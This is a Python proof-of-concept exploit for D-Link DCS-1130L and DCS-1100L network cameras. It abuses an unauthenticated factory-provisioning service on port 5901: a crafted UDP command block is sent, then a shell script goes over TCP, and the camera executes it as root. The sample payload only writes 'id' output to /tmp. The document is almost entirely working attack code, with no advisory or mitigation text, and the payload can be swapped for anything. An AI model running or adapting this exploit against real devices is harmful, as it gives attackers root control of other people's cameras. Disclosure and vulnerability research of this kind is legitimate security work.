#!/usr/bin/env python3
# PoC - D-Link DCS-1130L / DCS-1100L firmware v1.08.8707
# Unauthenticated factory-provisioning command execution in /sbin/mfg_search
# (UDP 5901 command channel + TCP 5901 payload channel).
#


#
# Usage: python3 poc.py <device-ip>
import socket, struct, sys, time

MAGIC = b"ALPHA-MFG-TEST"
CMD_BOOT_MFG = 2

payload = b"""#!/bin/sh
# mfg_pl1029cam sn00py
id > /tmp/mfg_rce_proof
echo done > /tmp/mfg_boot_finished
"""

def command_block(length):
    b = bytearray(64)
    b[0:len(MAGIC)] = MAGIC
    struct.pack_into("<I", b, 16, CMD_BOOT_MFG)   # command
    struct.pack_into("<I", b, 20, length)         # payload length
    return bytes(b)

def main(host):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(40)
    s.sendto(command_block(len(payload)), (host, 5901))
    time.sleep(0.3)
    t = socket.create_connection((host, 5901), timeout=10)
    t.sendall(payload)
    t.shutdown(socket.SHUT_WR)
    t.close()
    while True:
        try:
            data, _ = s.recvfrom(256)
        except socket.timeout:
            break
        if b"OK" in data:
            print("device replied OK - payload executed as root")
            print("check: ls -l /tmp/mfg_rce_proof; cat /tmp/mfg_rce_proof")
            return 0
        if b"ERR" in data:
            print("device replied ERR")
            return 1
    print("no final status received")
    return 1

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print(__doc__ or "usage: poc.py <device-ip>")
        sys.exit(2)
    sys.exit(main(sys.argv[1]))
